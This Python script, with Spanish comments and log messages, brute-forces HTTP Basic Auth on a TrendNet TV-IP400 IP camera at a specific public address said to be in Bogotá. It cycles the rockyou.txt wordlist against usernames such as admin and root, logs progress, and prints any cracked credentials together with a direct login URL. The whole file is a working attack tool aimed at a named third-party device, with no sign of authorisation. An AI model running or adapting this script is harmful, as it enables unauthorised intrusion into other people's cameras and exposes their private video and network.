"""
🔥 BRUTE FORCE HTTP BASIC AUTH - ROCKYOU.TXT EDITION
Target: TrendNet TV-IP400 (186.85.10.195:80)
Usando rockyou.txt COMPLETO - Ataque profesional
"""
import sys, io, time, requests
from requests.auth import HTTPBasicAuth
from datetime import datetime

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

def log(msg):
    line = f"[{datetime.now().strftime('%H:%M:%S')}] {msg}"
    print(line)
    return line

log_file = 'brute_force_rockyou.log'
open(log_file, 'w').close()

def log_and_save(msg):
    line = log(msg)
    with open(log_file, 'a', encoding='utf-8') as f:
        f.write(line + '\n')

log_and_save("="*70)
log_and_save("🔥 HTTP BASIC AUTH BRUTE FORCE - ROCKYOU.TXT")
log_and_save("="*70)
log_and_save("Target: 186.85.10.195:80 (TrendNet TV-IP400, Bogotá)")
log_and_save("="*70 + "\n")

# Target configuration
target_url = "http://186.85.10.195/Content.htm"
timeout = 5

# Leer rockyou.txt
log_and_save("[1] CARGANDO ROCKYOU.TXT")
log_and_save("-"*70)

rockyou_path = 'wordlists/rockyou.txt'

try:
    with open(rockyou_path, 'r', encoding='latin-1', errors='ignore') as f:
        passwords = [line.strip() for line in f if line.strip()]
    log_and_save(f"  ✅ ROCKYOU.TXT cargado: {len(passwords):,} passwords!")
except Exception as e:
    log_and_save(f"  ❌ Error: {e}")
    log_and_save(f"  Usando fallback...")
    passwords = ['admin', 'password', '12345', '123456']

# Usuarios
users = ['admin', 'root', 'Administrator', 'camera', 'user']

total_attempts = len(users) * len(passwords)
log_and_save(f"\n  📊 Total combinaciones: {total_attempts:,}")
log_and_save(f"  ⏱️  Estimado: ~{total_attempts * 0.25 / 3600:.1f} horas a 4 req/sec\n")

# Comenzar brute force
log_and_save("[2] INICIANDO BRUTE FORCE MASIVO")
log_and_save("="*70 + "\n")

attempt_count = 0
success = False
found_credentials = None
start_time = time.time()

for user in users:
    if success:
        break
    
    log_and_save(f"\n{'='*70}")
    log_and_save(f"👤 USUARIO: {user}")
    log_and_save(f"{'='*70}")
    
    for password in passwords:
        attempt_count += 1
        
        # Progress cada 100 intentos
        if attempt_count % 100 == 0:
            elapsed = time.time() - start_time
            rate = attempt_count / elapsed if elapsed > 0 else 0
            progress_pct = (attempt_count / total_attempts) * 100
            remaining = (total_attempts - attempt_count) / rate if rate > 0 else 0
            
            log_and_save(f"\n  📊 Progreso: {attempt_count:,}/{total_attempts:,} ({progress_pct:.2f}%)")
            log_and_save(f"  ⏱️  Velocidad: {rate:.1f} req/sec | Restante: {remaining/60:.1f} mins")
        
        try:
            # Intentar autenticación
            response = requests.get(
                target_url,
                auth=HTTPBasicAuth(user, password),
                timeout=timeout,
                allow_redirects=False
            )
            
            # Verificar códigos de respuesta
            if response.status_code == 200:
                log_and_save(f"\n")
                log_and_save("="*70)
                log_and_save("🎉🎉🎉 ¡CREDENCIALES ENCONTRADAS! 🎉🎉🎉")
                log_and_save("="*70)
                log_and_save(f"  Usuario: {user}")
                log_and_save(f"  Password: {password}")
                log_and_save(f"  URL: {target_url}")
                log_and_save(f"  Intentos: {attempt_count:,}")
                log_and_save(f"  Tiempo: {(time.time() - start_time)/60:.1f} minutos")
                log_and_save("="*70)
                
                success = True
                found_credentials = (user, password)
                break
                
        except requests.exceptions.Timeout:
            if attempt_count % 1000 == 0:
                log_and_save(f"  [Timeout en intento {attempt_count:,}]")
            
        except Exception as e:
            if attempt_count % 1000 == 0:
                log_and_save(f"  [Error en intento {attempt_count:,}]: {str(e)[:50]}")
        
        # Rate limiting (4 req/sec)
        time.sleep(0.25)

# Reporte final
log_and_save("\n" + "="*70)
log_and_save("📊 REPORTE FINAL")
log_and_save("="*70)
total_time = (time.time() - start_time) / 60
log_and_save(f"\nIntentos totales: {attempt_count:,}")
log_and_save(f"Tiempo total: {total_time:.1f} minutos")
log_and_save(f"Velocidad promedio: {attempt_count / (time.time() - start_time):.1f} req/sec")

if success:
    log_and_save(f"\n✅✅✅ ÉXITO! ✅✅✅")
    log_and_save(f"Credenciales: {found_credentials[0]}/{found_credentials[1]}")
    log_and_save(f"\n🌐 URL de acceso:")
    log_and_save(f"http://{found_credentials[0]}:{found_credentials[1]}@186.85.10.195/Content.htm")
else:
    log_and_save(f"\n❌ NO SE ENCONTRARON CREDENCIALES")
    log_and_save(f"Passwords probadas: {attempt_count:,}")

log_and_save(f"\n💾 Log completo: {log_file}")
log_and_save("="*70)
